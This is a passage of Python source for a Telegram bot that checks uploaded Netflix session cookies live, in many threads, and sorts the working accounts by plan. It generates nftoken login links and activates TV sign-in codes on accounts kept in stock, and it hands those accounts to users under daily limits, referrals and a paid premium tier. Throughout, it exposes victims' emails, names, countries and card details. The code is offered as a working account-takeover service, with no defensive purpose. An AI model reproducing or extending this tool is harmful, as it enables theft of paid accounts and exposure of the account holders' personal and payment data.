    checks_left = "∞" if (is_admin(user_id) or prof.get("premium")) else str(prof.get("checks", 0))
    prem_icon   = "✅" if prof.get("premium") else "❌"
    pending     = prof.get("pending_refs", 0)
    referrals   = prof.get("referrals", 0)
    return (
        "🎬 <b>NF BOT</b> 🎬\n"
        "──────────────────\n"
        "<blockquote>"
        "🗂 Status\n"
        f"├ Basic: {basic_count}\n"
        f"├ Standard: {standard_count}\n"
        f"├ Premium: {premium_count}\n"
        f"├ Checks: {checks_left}\n"
        f"├ Premium: {prem_icon}\n"
        f"├ Pending refs: {pending}\n"
        f"└ Referrals: {referrals}"
        "</blockquote>"
    )


def handle_start(chat_id, user_id, referrer_uid: int = None):
    # handle referral if came via deep link
    if referrer_uid and referrer_uid != user_id:
        process_referral(user_id, referrer_uid)
    send_message(chat_id, nf_status_card(user_id), reply_markup=main_menu_kb(user_id))


def handle_help(chat_id, user_id):
    send_message(
        chat_id,
        "❓ <b>HELP</b>\n"
        "──────────────────\n"
        "<blockquote>"
        "🔑 <b>Check</b> — send ZIP/TXT cookies · bot checks live · shows hits by plan\n\n"
        "✨ <b>Purify</b> — filter your cookie file, keep only working hits\n\n"
        "✂️ <b>Split</b> — split a large cookie file by plan into separate TXTs\n\n"
        "📺 <b>TV Login</b> — open netflix.com/tv2 on TV → send code here → auto-activate\n\n"
        "🟢 <b>Get Basic/Standard/Premium</b> — bot grabs a working account from stock\n\n"
        "⭐ <b>Premium</b> — upgrade for unlimited checks\n\n"
        "🔗 <b>Referral</b> — get your invite link · earn checks per referral\n\n"
        f"🎁 <b>Claim Referral</b> — convert pending refs to checks (+{REFERRAL_CHECKS} each)"
        "</blockquote>\n"
        "──────────────────\n"
        f"⚡ Default checks: <b>{DEFAULT_CHECKS}</b>  ·  Per referral: <b>+{REFERRAL_CHECKS}</b>",
        reply_markup=main_menu_kb(user_id),
    )


def handle_my_stats(chat_id, user_id):
    prof = get_profile(user_id)
    store = load_store()
    basic_count    = len(store.get("basic", []))
    standard_count = len(store.get("standard", []))
    premium_count  = len(store.get("premium", []))
    checks_left = "∞" if (is_admin(user_id) or prof.get("premium")) else str(prof.get("checks", 0))
    prem_icon   = "✅" if prof.get("premium") else "❌"
    pending     = prof.get("pending_refs", 0)
    referrals   = prof.get("referrals", 0)
    joined      = (prof.get("joined") or "")[:10]
    send_message(
        chat_id,
        "📊 <b>MY STATS</b>\n"
        "──────────────────\n"
        "<blockquote>"
        "🗂 Status\n"
        f"├ Basic: {basic_count}\n"
        f"├ Standard: {standard_count}\n"
        f"├ Premium: {premium_count}\n"
        f"├ Checks: {checks_left}\n"
        f"├ Premium: {prem_icon}\n"
        f"├ Pending refs: {pending}\n"
        f"├ Referrals: {referrals}\n"
        f"└ Joined: {joined or '—'}"
        "</blockquote>",
        reply_markup=main_menu_kb(user_id),
    )

# keep old name as alias
def handle_my_limit(chat_id, user_id):
    handle_my_stats(chat_id, user_id)


def handle_live_hits(chat_id, user_id):
    with hits_lock:
        hits = live_hits.get(user_id, [])
    if not hits:
        send_message(chat_id, "🔥 <b>LIVE HITS</b>\n<blockquote>No hits yet — send a cookie file first to start checking</blockquote>")
        return
    plan_icons = {"premium": "👑", "standard": "⭐", "basic": "📺", "mobile": "📱", "other": "🔹"}
    lines = [f"🔥 <b>LIVE HITS</b> — <code>{len(hits)}</code> total\n<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>"]
    for h in hits[-25:]:
        icon = plan_icons.get((h.get("plan") or "").lower(), "🔹")
        extra = " ➕" if h.get("extra_members") else ""
        lines.append(f"{icon} <code>[{h.get('country','??')}]</code> {h.get('email','?')} — <b>{h.get('plan','?')}</b>{extra}")
    send_message(chat_id, "\n".join(lines))


# ── PURIFY ────────────────────────────────────────────────────────────────────
def handle_purify_start(chat_id, user_id):
    """Ask user to send a file; bot returns only working cookies as a clean TXT."""
    if not deduct_check(user_id, 0):  # gate: just check they have profile
        pass
    with state_lock:
        pending_state[user_id] = {"mode": "purify"}
    send_message(
        chat_id,
        "✨ <b>PURIFY</b>\n"
        "──────────────────\n"
        "<blockquote>"
        "Send your ZIP or TXT cookie file.\n"
        "Bot checks every cookie live and returns a clean file with only working hits — dead ones removed."
        "</blockquote>",
        reply_markup=kb([[btn("❌ Cancel", "cancel_action")]]),
    )


def run_purify_job(chat_id, user_id, file_bytes, fname):
    """Check cookies and send back only working ones as a clean TXT."""
    if not deduct_check(user_id, 1):
        send_message(
            chat_id,
            "❌ <b>OUT OF CHECKS</b>\n"
            "<blockquote>You have 0 checks left.\n"
            "Refer friends to earn more, or upgrade to ⭐ Premium.</blockquote>",
            reply_markup=main_menu_kb(user_id),
        )
        return
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        send_message(chat_id, "❌ No valid cookies found in that file.", reply_markup=main_menu_kb(user_id))
        return
    total = len(items)
    mid = send_message(chat_id, f"✨ <b>Purifying...</b> <code>0/{total}</code>")
    working = []
    start_t = time.time()
    for i, (label, cookies) in enumerate(items):
        res = check_one_cookie(cookies, label, need_token=False)
        if res["status"] == "working":
            working.append((label, cookies, res))
        if mid and (i + 1) % 5 == 0:
            pct = int(100 * (i + 1) / total)
            edit_message(chat_id, mid, f"✨ <b>Purifying...</b> <code>{i+1}/{total}</code> ({pct}%)")
    elapsed = int(time.time() - start_t)
    if not working:
        edit_message(chat_id, mid, f"✨ <b>Purify done</b> — 0 working hits out of {total} 😕")
        return
    buf = io.StringIO()
    for label, cookies, res in working:
        buf.write(f"# {label}\n")
        buf.write(f"Email: {res.get('email','?')}\n")
        buf.write(f"Plan: {res.get('plan','?')}\n")
        buf.write(f"Country: {res.get('country','?')}\n")
        buf.write(f"Cookie: {cookies_to_header(cookies)}\n\n")
    out_bytes = buf.getvalue().encode("utf-8")
    edit_message(
        chat_id, mid,
        f"✨ <b>PURIFY DONE</b>\n"
        "──────────────────\n"
        "<blockquote>"
        f"📦 Checked: <b>{total}</b>\n"
        f"✅ Working: <b>{len(working)}</b>\n"
        f"❌ Dead: <b>{total - len(working)}</b>\n"
        f"⏱ Time: <b>{elapsed}s</b>"
        "</blockquote>"
    )
    send_document(chat_id, out_bytes, f"purified_{len(working)}.txt", caption="✨ Clean cookies — working only")


# ── SPLIT ─────────────────────────────────────────────────────────────────────
def handle_split_start(chat_id, user_id):
    """Ask user to send a file; bot splits it by plan (no live check needed)."""
    with state_lock:
        pending_state[user_id] = {"mode": "split"}
    send_message(
        chat_id,
        "✂️ <b>SPLIT</b>\n"
        "──────────────────\n"
        "<blockquote>"
        "Send your ZIP or TXT cookie file.\n"
        "Bot checks each cookie and splits them into separate TXT files by plan:\n"
        "basic.txt · standard.txt · premium.txt · mobile.txt"
        "</blockquote>",
        reply_markup=kb([[btn("❌ Cancel", "cancel_action")]]),
    )


def run_split_job(chat_id, user_id, file_bytes, fname):
    """Split cookies by plan and send back one file per plan."""
    if not deduct_check(user_id, 1):
        send_message(
            chat_id,
            "❌ <b>OUT OF CHECKS</b>\n"
            "<blockquote>You have 0 checks left.\n"
            "Refer friends to earn more, or upgrade to ⭐ Premium.</blockquote>",
            reply_markup=main_menu_kb(user_id),
        )
        return
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        send_message(chat_id, "❌ No valid cookies found.", reply_markup=main_menu_kb(user_id))
        return
    total = len(items)
    mid = send_message(chat_id, f"✂️ <b>Splitting...</b> <code>0/{total}</code>")
    by_plan: Dict[str, list] = {}
    start_t = time.time()
    for i, (label, cookies) in enumerate(items):
        res = check_one_cookie(cookies, label, need_token=False)
        if res["status"] == "working":
            pk = res.get("plan_key") or "other"
            by_plan.setdefault(pk, []).append((label, cookies, res))
        if mid and (i + 1) % 5 == 0:
            pct = int(100 * (i + 1) / total)
            edit_message(chat_id, mid, f"✂️ <b>Splitting...</b> <code>{i+1}/{total}</code> ({pct}%)")
    elapsed = int(time.time() - start_t)
    total_working = sum(len(v) for v in by_plan.values())
    edit_message(
        chat_id, mid,
        f"✂️ <b>SPLIT DONE</b>\n"
        "──────────────────\n"
        "<blockquote>"
        f"📦 Checked: <b>{total}</b>\n"
        f"✅ Working: <b>{total_working}</b>\n"
        f"📂 Plans: <b>{len(by_plan)}</b>\n"
        f"⏱ Time: <b>{elapsed}s</b>"
        "</blockquote>\n"
        "Sending plan files below 👇"
    )
    if not by_plan:
        return
    # build a zip with one txt per plan
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for pk, entries in by_plan.items():
            buf = io.StringIO()
            for label, cookies, res in entries:
                buf.write(f"# {label}\n")
                buf.write(f"Email: {res.get('email','?')}\n")
                buf.write(f"Plan: {res.get('plan','?')}\n")
                buf.write(f"Country: {res.get('country','?')}\n")
                buf.write(f"Cookie: {cookies_to_header(cookies)}\n\n")
            zf.writestr(f"{pk}.txt", buf.getvalue())
    zip_buf.seek(0)
    send_document(
        chat_id,
        zip_buf.read(),
        f"split_{total_working}.zip",
        caption=f"✂️ Split result — {total_working} hits across {len(by_plan)} plan(s)"
    )


# ── REFERRAL ──────────────────────────────────────────────────────────────────
def handle_referral(chat_id, user_id):
    global BOT_USERNAME
    prof = get_profile(user_id)
    pending  = prof.get("pending_refs", 0)
    total_r  = prof.get("referrals", 0)
    checks   = prof.get("checks", 0)
    if not BOT_USERNAME:
        j = api("getMe", {})
        if j.get("ok"):
            BOT_USERNAME = j["result"].get("username", "")
    link = f"https://t.me/{BOT_USERNAME}?start=ref{user_id}" if BOT_USERNAME else "—"
    send_message(
        chat_id,
        "🔗 <b>REFERRAL</b>\n"
        "──────────────────\n"
        "<blockquote>"
        f"Your invite link:\n<code>{link}</code>\n\n"
        f"📨 Pending refs: <b>{pending}</b>\n"
        f"✅ Total refs: <b>{total_r}</b>\n"
        f"🔑 Checks balance: <b>{checks}</b>\n\n"
        f"Each referral = <b>+{REFERRAL_CHECKS}</b> checks\n"
        "Use 🎁 Claim Referral to convert pending refs."
        "</blockquote>",
        reply_markup=main_menu_kb(user_id),
    )


def handle_claim_referral(chat_id, user_id):
    added = claim_referral_rewards(user_id)
    if added == 0:
        send_message(
            chat_id,
            "🎁 <b>CLAIM REFERRAL</b>\n"
            "<blockquote>No pending referrals to claim right now.\n"
            "Share your invite link to earn checks!</blockquote>",
            reply_markup=main_menu_kb(user_id),
        )
        return
    prof = get_profile(user_id)
    send_message(
        chat_id,
        "🎁 <b>REFERRAL CLAIMED!</b>\n"
        "──────────────────\n"
        "<blockquote>"
        f"✅ Added: <b>+{added}</b> checks\n"
        f"🔑 New balance: <b>{prof.get('checks', 0)}</b> checks"
        "</blockquote>",
        reply_markup=main_menu_kb(user_id),
    )


# ── PREMIUM INFO ──────────────────────────────────────────────────────────────
def handle_premium_info(chat_id, user_id):
    prof = get_profile(user_id)
    current = "✅ Active" if prof.get("premium") else "❌ Not active"
    send_message(
        chat_id,
        "⭐ <b>PREMIUM</b>\n"
        "──────────────────\n"
        "<blockquote>"
        f"Status: <b>{current}</b>\n\n"
        f"Premium gives you:\n"
        f"• Unlimited checks (∞)\n"
        f"• Priority stock access\n"
        f"• {PREMIUM_CHECKS} checks on upgrade\n\n"
        "To get Premium, contact the developer."
        "</blockquote>",
        reply_markup=kb([
            [{"text": "👨‍💻 Contact Dev", "url": DEV_LINK}],
        ]),
    )


# ── DEV ───────────────────────────────────────────────────────────────────────
def handle_dev(chat_id, user_id):
    send_message(
        chat_id,
        "👨‍💻 <b>DEVELOPER</b>\n"
        "<blockquote>Contact the developer for Premium, support, or custom orders.</blockquote>",
        reply_markup=kb([
            [{"text": "👨‍💻 Open Dev", "url": DEV_LINK}],
        ]),
    )


def handle_get_login_start(chat_id, user_id):
    """Generic entry — shows plan picker (legacy path)."""
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>"
        )
        return
    remaining = DAILY_LINK_LIMIT - used
    send_message(
        chat_id,
        f"🔗 <b>GET LOGIN</b>\n"
        f"<blockquote>⚡ Used today: <b>{used}</b> / <b>{DAILY_LINK_LIMIT}</b> · Remaining: <b>{remaining}</b></blockquote>\n"
        f"💎 Choose your plan below:",
        reply_markup=plan_inline("login"),
    )


def handle_get_plan_direct(chat_id, user_id, plan_key: str, username: str = ""):
    """Direct get — triggered by Get Basic / Get Standard / Get Premium buttons."""
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>",
            reply_markup=main_menu_kb(user_id),
        )
        return
    deliver_login(chat_id, user_id, plan_key, username=username)


def handle_tv_login_start(chat_id, user_id):
    used = user_daily_count(user_id)
    if used >= DAILY_LINK_LIMIT and not is_admin(user_id):
        send_message(
            chat_id,
            f"🚫 <b>DAILY LIMIT REACHED</b>\n"
            f"<blockquote>You've used all <b>{DAILY_LINK_LIMIT}</b> login slots for today\nCome back tomorrow ⏳</blockquote>"
        )
        return
    send_message(
        chat_id,
        "📺 <b>NETFLIX TV LOGIN</b>\n"
        "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        "1️⃣ Open <b>Netflix</b> on your TV\n"
        "2️⃣ Go to <b>Sign In</b> → <b>Use a Sign-In Code</b>\n"
        "3️⃣ Choose your plan below\n"
        "4️⃣ Send the code here — bot auto-activates 🚀",
        reply_markup=plan_inline("tvplan"),
    )


def deliver_login(chat_id, user_id, plan_key: str, username: str = ""):
    msg_id = send_message(
        chat_id,
        f"⏳ <b>FETCHING {plan_key.upper()}</b>\n"
        f"<blockquote>🔍 Verifying live cookie...\n⚡ Generating nftoken...\n💎 Almost ready...</blockquote>",
    )
    taken = take_from_store(plan_key, need_token=True)
    if not taken:
        edit_message(
            chat_id, msg_id,
            f"❌ <b>NO LIVE {plan_key.upper()} STOCK</b>\n"
            f"<blockquote>Admin needs to upload fresh cookies first\nTry a different plan or check back later</blockquote>",
        )
        return
    res = taken["check"]
    jar = cookies_to_dict(res.get("cookies") or [])
    nid = res.get("netflix_id") or jar.get("NetflixId")
    sec = jar.get("SecureNetflixId")
    res["netflix_id"] = nid

    # Always try token with NetflixId + SecureNetflixId
    tok = res.get("token")
    if not tok and nid:
        for _ in range(3):
            tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar)
            if tok:
                break
            time.sleep(0.7)
    if tok:
        links = build_nftoken_links(tok)
        res["token"] = tok
        res["login_pc"] = links["pc"]
        res["login_mobile"] = links["mobile"]
        res["login_tv"] = links["tv"]
        res["login_home"] = links.get("home")

    if not is_admin(user_id):
        inc_user_daily(user_id)

    card = format_account_card(res)
    markup = None
    long_links = False
    if res.get("login_pc"):
        def _u(u):
            u = u or ""
            if not u.startswith("http"):
                return None
            if len(u) > 1800:
                return "LONG"
            return u
        rows = []
        pc = _u(res.get("login_pc"))
        mob_web = _u(res.get("login_mobile_web") or res.get("mobile_web"))
        # intent:// not allowed in Telegram URL buttons — only https
        if pc and pc != "LONG":
            rows.append([{"text": "🖥  PC Login  →  Open in Browser", "url": pc}])
        if mob_web and mob_web != "LONG":
            rows.append([{"text": "📱  Mobile Web Login", "url": mob_web}])
        if pc == "LONG" or mob_web == "LONG":
            long_links = True
        if rows:
            markup = {"inline_keyboard": rows}
    else:
        card += "\n\n<blockquote>⚠️ nftoken generation failed — cookie is still valid\nTry Get Login again or switch to TV Login</blockquote>"

    ok = edit_message(chat_id, msg_id, card, reply_markup=markup)
    if not ok:
        send_message(chat_id, card, reply_markup=markup)

    # ── Logger: send card to LOG_CHANNEL ────────────────────────────────────
    log_action(
        username=username,
        user_id=user_id,
        command="get",
        email=res.get("email", ""),
        plan=res.get("plan", ""),
    )

    # If links too long for URL buttons, send clickable HTML links
    if long_links or (res.get("login_pc") and not markup):
        send_message(
            chat_id,
            "🔗 <b>LOGIN LINKS</b>\n"
            f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
            f"🖥 <b>PC Login</b>\n<a href=\"{res.get('login_pc')}\">→ Open PC Login</a>\n\n"
            f"📱 <b>Mobile Web</b>\n<a href=\"{res.get('login_mobile_web') or res.get('login_mobile')}\">→ Open Mobile Login</a>\n\n"
            f"<blockquote>📺 For TV login use the 📺 TV Login button in main menu</blockquote>",
        )

    # Always send full links as document (works even if URL button too long)
    if res.get("login_pc"):
        body = (
            f"{'═'*28}\n"
            f"email: {res.get('email')}\n"
            f"plan: {res.get('plan')}\n"
            f"country: {res.get('country')}\n"
            f"name: {res.get('name')}\n"
            f"price: {res.get('price')}\n"
            f"payment: {res.get('pay_type') or res.get('card_brand')}\n"
            f"{'═'*28}\n\n"
            f"pc:\n{res.get('login_pc')}\n\n"
            f"mobile_app_intent:\n{res.get('login_mobile')}\n\n"
            f"mobile_web:\n{res.get('login_mobile_web') or ''}\n\n"
            f"(tv: use tv login in bot)\n"
        )
        send_document(chat_id, body.encode("utf-8"), f"login_{plan_key}.txt", "🔗 full login links\n<blockquote>⚠️ links expire in ~2 hours — open soon</blockquote>")
        # Mobile open-in-app instructions (intent cannot be a Telegram URL button)
        mob_intent = res.get("login_mobile") or ""
        mob_web = res.get("login_mobile_web") or ""
        if mob_intent.startswith("intent:"):
            send_message(
                chat_id,
                "📱 <b>MOBILE — OPEN IN NETFLIX APP</b>\n"
                "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
                "1️⃣ Copy the intent link below\n"
                "2️⃣ Paste in <b>Chrome</b> address bar → tap Enter\n"
                "3️⃣ Chrome asks 'Open with Netflix' → tap <b>Allow</b>\n\n"
                f"<code>{mob_intent[:3500]}</code>\n\n"
                f"📎 Fallback web link:\n<code>{mob_web[:500]}</code>",
            )
        elif mob_web:
            send_message(
                chat_id,
                "📱 <b>MOBILE LOGIN</b>\n"
                "<blockquote>⚠️ Open this in Chrome — NOT the Telegram in-app browser</blockquote>\n"
                f"<code>{mob_web[:3500]}</code>",
            )
        send_message(
            chat_id,
            "🖥 <b>PC LOGIN TIPS</b>\n"
            "<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
            "1️⃣ Open the PC link in <b>Chrome</b> or <b>Edge</b> on your computer\n"
            "2️⃣ Do <b>NOT</b> use the Telegram in-app browser\n"
            "3️⃣ Already logged into another Netflix? Use <b>Incognito Mode</b>\n"
            "4️⃣ Link expires in <b>~2 hours</b> — open it soon ⏳",
        )
    elif nid:
        send_message(
            chat_id,
            f"⚠️ <b>TOKEN GENERATION FAILED</b>\n"
            f"<blockquote>📧 Account: <code>{res.get('email')}</code>\n"
            f"Cookie is still valid — try Get Login again to retry</blockquote>",
        )


    request_proof(chat_id, user_id, "netflix_login", {
        "email": res.get("email"), "plan": res.get("plan"),
        "country": res.get("country"), "expires": "~2 hours",
    })


def start_tv_wait(chat_id, user_id, plan_key: str):
    taken = take_from_store(plan_key, need_token=False)
    if not taken:
        send_message(chat_id, f"❌ No live <b>{plan_key}</b> in store.")
        return
    with state_lock:
        pending_state[user_id] = {
            "mode": "tv_code",
            "plan": plan_key,
            "cookies": taken["check"]["cookies"],
            "entry_id": taken["entry"].get("id"),
            "email": taken["check"].get("email"),
        }
    if not is_admin(user_id):
        inc_user_daily(user_id)
    send_message(
        chat_id,
        f"📺 <b>PLAN RESERVED</b>\n"
        f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
        f"👑 Plan: <b>{plan_key.upper()}</b>\n"
        f"📧 Account: <code>{taken['check'].get('email')}</code>\n"
        f"<blockquote>📟 Now send the <b>TV code</b> shown at netflix.com/tv2 on your TV</blockquote>",
        reply_markup=kb([[btn("❌ Cancel TV Login", "cancel_tv")]]),
    )


def handle_tv_code(chat_id, user_id, code: str, username: str = ""):
    with state_lock:
        st = pending_state.get(user_id)
    if not st or st.get("mode") != "tv_code":
        send_message(chat_id, "No TV session. Use 📺 TV Login.")
        return
    mid = send_message(chat_id, "⏳ Activating TV code…")
    ok, msg = activate_tv_code(st["cookies"], code)
    with state_lock:
        pending_state.pop(user_id, None)
    if ok:
        edit_message(
            chat_id, mid,
            f"✅ <b>TV ACTIVATED!</b>\n"
            f"<blockquote>⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛⬛</blockquote>\n"
            f"📺 Status: <b>{msg}</b>\n"
            f"📧 Account: <code>{st.get('email')}</code>\n"
            f"<blockquote>🎬 Open Netflix on your TV — you should now be signed in</blockquote>"
        )
        # ── Logger ────────────────────────────────────────────────────────
        log_action(
            username=username,
            user_id=user_id,
            command="tv_login",
            email=st.get("email", ""),
            plan=st.get("plan", ""),
        )
        request_proof(chat_id, user_id, "netflix_tv", {
            "email": st.get("email"), "plan": st.get("plan"), "country": "—", "expires": "tv session",
        })
    else:
        edit_message(chat_id, mid, f"❌ {msg}")


def handle_admin_panel(chat_id, user_id):
    if not is_admin(user_id):
        send_message(chat_id, "⛔ Admin only.")
        return
    users_count = len(_load(USERS_FILE, {}))
    profiles = load_profiles()
    premium_users = sum(1 for p in profiles.values() if p.get("premium"))
    send_message(
        chat_id,
        "🛠 <b>ADMIN PANEL</b>\n"
        "──────────────────\n"
        + store_stats() +
        "\n──────────────────\n"
        f"👥 Total users: <b>{users_count}</b>\n"
        f"⭐ Premium users: <b>{premium_users}</b>\n"
        "──────────────────\n"
        "<blockquote>"
        "/addpremium &lt;uid&gt; — activate premium\n"
        "/rmpremium &lt;uid&gt; — remove premium\n"
        "/addchecks &lt;uid&gt; &lt;n&gt; — add checks"
        "</blockquote>",
        reply_markup=admin_menu_kb()
    )


def handle_admin_upload_prompt(chat_id, user_id):
    if not is_admin(user_id):
        return
    with state_lock:
        pending_state[user_id] = {"mode": "admin_upload"}
    send_message(chat_id, "📤 Send ZIP/TXT of cookies to add to <b>stock store</b>.")


def handle_clear_store(chat_id, user_id):
    if not is_admin(user_id):
        return
    save_store({"premium": [], "standard": [], "basic": [], "mobile": [], "other": []})
    send_message(chat_id, "🧹 Store cleared.", reply_markup=admin_menu_kb())


def run_check_job(chat_id, user_id, file_bytes, fname, status_mid, to_store: bool = False):
    items = load_cookies_from_upload(file_bytes, fname)
    if not items:
        edit_message(chat_id, status_mid, "❌ No valid cookies found.")
        with jobs_lock:
            user_jobs.pop(user_id, None)
        return
    total = len(items)
    edit_message(chat_id, status_mid, f"✅ Loaded <b>{total}</b>\n🚀 {MAX_THREADS} threads…",
                 reply_markup=kb([[btn("🔥 Live Hits", "live_hits")]]))

    start_t = time.time()
    counters = {"done": 0, "working": 0, "expired": 0, "errors": 0}
    current_label = {"v": items[0][0]}
    working_results = []
    seen_fp = set()
    lock = Lock()
    last_edit = {"t": 0.0}
    stop = threading.Event()

    def worker(label, cookies):
        with jobs_lock:
            if user_jobs.get(user_id, {}).get("cancel"):
                return
        current_label["v"] = label
        res = check_one_cookie(cookies, label, need_token=False)
        with lock:
            counters["done"] += 1
            if res["status"] == "working":
                fp = cookie_fingerprint(cookies)
                if fp and fp in seen_fp:
                    counters["expired"] += 1
                else:
                    if fp:
                        seen_fp.add(fp)
                    counters["working"] += 1
                    working_results.append(res)
                    with hits_lock:
                        live_hits.setdefault(user_id, []).append({
                            "email": res.get("email"), "plan": res.get("plan"),
                            "country": res.get("country"), "extra_members": res.get("extra_members"),
                        })
            elif res["status"] == "expired":
                counters["expired"] += 1
            else:
                counters["errors"] += 1

    def progress_loop():
        while not stop.is_set():
            now = time.time()
            if now - last_edit["t"] >= 1.0:
                last_edit["t"] = now
                edit_message(
                    chat_id, status_mid,
                    format_progress(counters["done"], total, counters["working"], counters["expired"],
                                    counters["errors"], current_label["v"], now - start_t),
                    reply_markup=kb([[btn("🔥 Live Hits", "live_hits")]]),
                )
            time.sleep(1.0)

    threading.Thread(target=progress_loop, daemon=True).start()
    with ThreadPoolExecutor(max_workers=MAX_THREADS) as ex:
        futs = [ex.submit(worker, lab, cks) for lab, cks in items]
        for _ in as_completed(futs):
            with jobs_lock:
                if user_jobs.get(user_id, {}).get("cancel"):
                    break
    stop.set()

    with jobs_lock:
        user_jobs[user_id] = {"done": True, "working_results": working_results}

    elapsed = time.time() - start_t
    by_plan: Dict[str, List] = {}
    countries: Dict[str, int] = {}
    for h in working_results:
        pk = h.get("plan_key") or "other"
        by_plan.setdefault(pk, []).append(h)
        cc = (h.get("country") or "XX").upper()
        countries[cc] = countries.get(cc, 0) + 1
    top_c = sorted(countries.items(), key=lambda x: -x[1])[:10]
    c_lines = "\n".join(f"  <code>{c}</code>: {n}" for c, n in top_c)
    summary = (
        f"✅ <b>Check complete</b>\n\n📦 Total: <b>{total}</b>\n✅ Working: <b>{counters['working']}</b>\n"
        f"❌ Expired: <b>{counters['expired']}</b>\n⚠️ Errors: <b>{counters['errors']}</b>\n"
        f"⏱ {int(elapsed)}s\n\n🌍 Countries:\n{c_lines or '—'}"
    )
    if to_store and is_admin(user_id):
        counts = store_add_working(working_results)
        summary += (
            f"\n\n📤 <b>stock update</b>\n"
            f"• premium: <b>{counts.get('premium',0)}</b>\n"
            f"• standard: <b>{counts.get('standard',0)}</b>\n"
            f"• basic: <b>{counts.get('basic',0)}</b>\n"
            f"• mobile: <b>{counts.get('mobile',0)}</b>\n"
            f"• other: <b>{counts.get('other',0)}</b>\n"
            f"total added: <b>{counts.get('total',0)}</b>"
        )

    rows = [[btn("🔗 Generate Links (batch)", "gen_links_batch"), btn("📄 All Hits TXT", "all_hits_txt")]]
    for pk, lst in by_plan.items():
        rows.append([btn(f"📄 {pk.title()} ({len(lst)})", f"plan_txt:{pk}")])
    rows.append([btn("🔥 Live Hits", "live_hits")])
    edit_message(chat_id, status_mid, summary, reply_markup=kb(rows))

    # ── Logger: log check result ─────────────────────────────────────────────
    if counters.get("working", 0) > 0:
        plan_summary = " | ".join(f"{pk}:{len(v)}" for pk, v in by_plan.items())
        log_action(
            username=_check_usernames.get(user_id, ""),
            user_id=user_id,
            command="check",
            extra=f"{counters['working']}/{total} hits · {plan_summary}",
        )

    # plan-separated TXT + full ZIP
    if working_results:
        # one TXT per plan with full info (no token yet — use gen links)
        for pk, lst in by_plan.items():
            buf = io.StringIO()
            for h in lst:
                buf.write(f"Email: {h.get('email')}\nPlan: {h.get('plan')}\nCountry: {h.get('country')}\n")
                buf.write(f"Extra: {h.get('extra_members')}\nName: {h.get('name')}\nPrice: {h.get('price')}\n")
                buf.write(f"Cookie: {cookies_to_header(h['cookies'])}\n\n")
            send_document(chat_id, buf.getvalue().encode(), f"hits_{pk}.txt", f"📄 {pk.title()} — {len(lst)} accounts")

        zip_buf = io.BytesIO()
        with zipfile.ZipFile(zip_buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for i, h in enumerate(working_results):
                safe = re.sub(r'[<>:"/\\|?*]', "_", h.get("email") or "x")
                name = f"{i:03d}_[{h.get('country')}] [{safe}] - {h.get('plan')}.json"
                payload = list(h["cookies"]) + [{"_meta": {k: h.get(k) for k in ("plan", "email", "country", "extra_members", "price")}}]
                zf.writestr(name, json.dumps(payload, indent=2, ensure_ascii=False))
        zip_buf.seek(0)
        send_document(chat_id, zip_buf.read(), "working_netflix_cookies.zip", f"✅ {len(working_results)} working")


def gen_links_for_results(chat_id, user_id):
    """Generate nftoken links for ALL working accounts from last check."""
    with jobs_lock:
        working = (user_jobs.get(user_id) or {}).get("working_results") or []
    if not working:
        send_message(chat_id, "No hits in last check.")
        return
    total = len(working)
    mid = send_message(chat_id, f"⏳ Generating nftoken links for <b>all {total}</b> accounts…")
    lines = []
    ok = 0
    fail = 0
    # Progress every N accounts
    for i, h in enumerate(working, 1):
        jar = cookies_to_dict(h.get("cookies") or [])
        nid = h.get("netflix_id") or jar.get("NetflixId")
        sec = jar.get("SecureNetflixId")
        tok = generate_nftoken(nid, secure_id=sec, extra_cookies=jar) if nid else None
        if not tok:
            fail += 1
            lines.append(
                f"═══ {h.get('email')} | {h.get('plan')} | {h.get('country')} ═══\n"
                f"TOKEN: FAILED\nCookie: {cookies_to_header(h.get('cookies') or [])}\n\n"
            )
            if i % 10 == 0 or i == total:
                edit_message(chat_id, mid, f"⏳ Links {i}/{total} — ok {ok} fail {fail}")
            continue
        links = build_nftoken_links(tok)
        ok += 1
        block = (
            f"═══ {h.get('email')} | {h.get('plan')} | {h.get('country')} ═══\n"
            f"Name: {h.get('name') or '—'}\n"
            f"Price: {h.get('price') or '—'}\n"
            f"Extra: {h.get('extra_members')}\n"
            f"PC: {links['pc']}\n"
            f"Mobile: {links['mobile']}\n"
            
            f"Cookie: {cookies_to_header(h.get('cookies') or [])}\n\n"
        )
        lines.append(block)
        # Send every account as chat card with URL buttons
        markup = {
            "inline_keyboard": [
                [{"text": "🖥 PC Login", "url": links["pc"][:2000]}],
                [{"text": "📱 Mobile", "url": (links.get("mobile_web") or links["mobile"])[:2000]}],
            ]
        }
        extra = " | Extra" if h.get("extra_members") else ""
        pay = h.get("pay_type") or h.get("card_brand") or "—"
        if h.get("card_last4"):
            pay = f"{pay} {h.get('card_last4')}"
        plan_icons = {"premium": "👑", "standard": "⭐", "basic": "📺", "mobile": "📱"}
        picon = plan_icons.get((h.get("plan") or "").lower(), "🎬")
        send_message(
            chat_id,
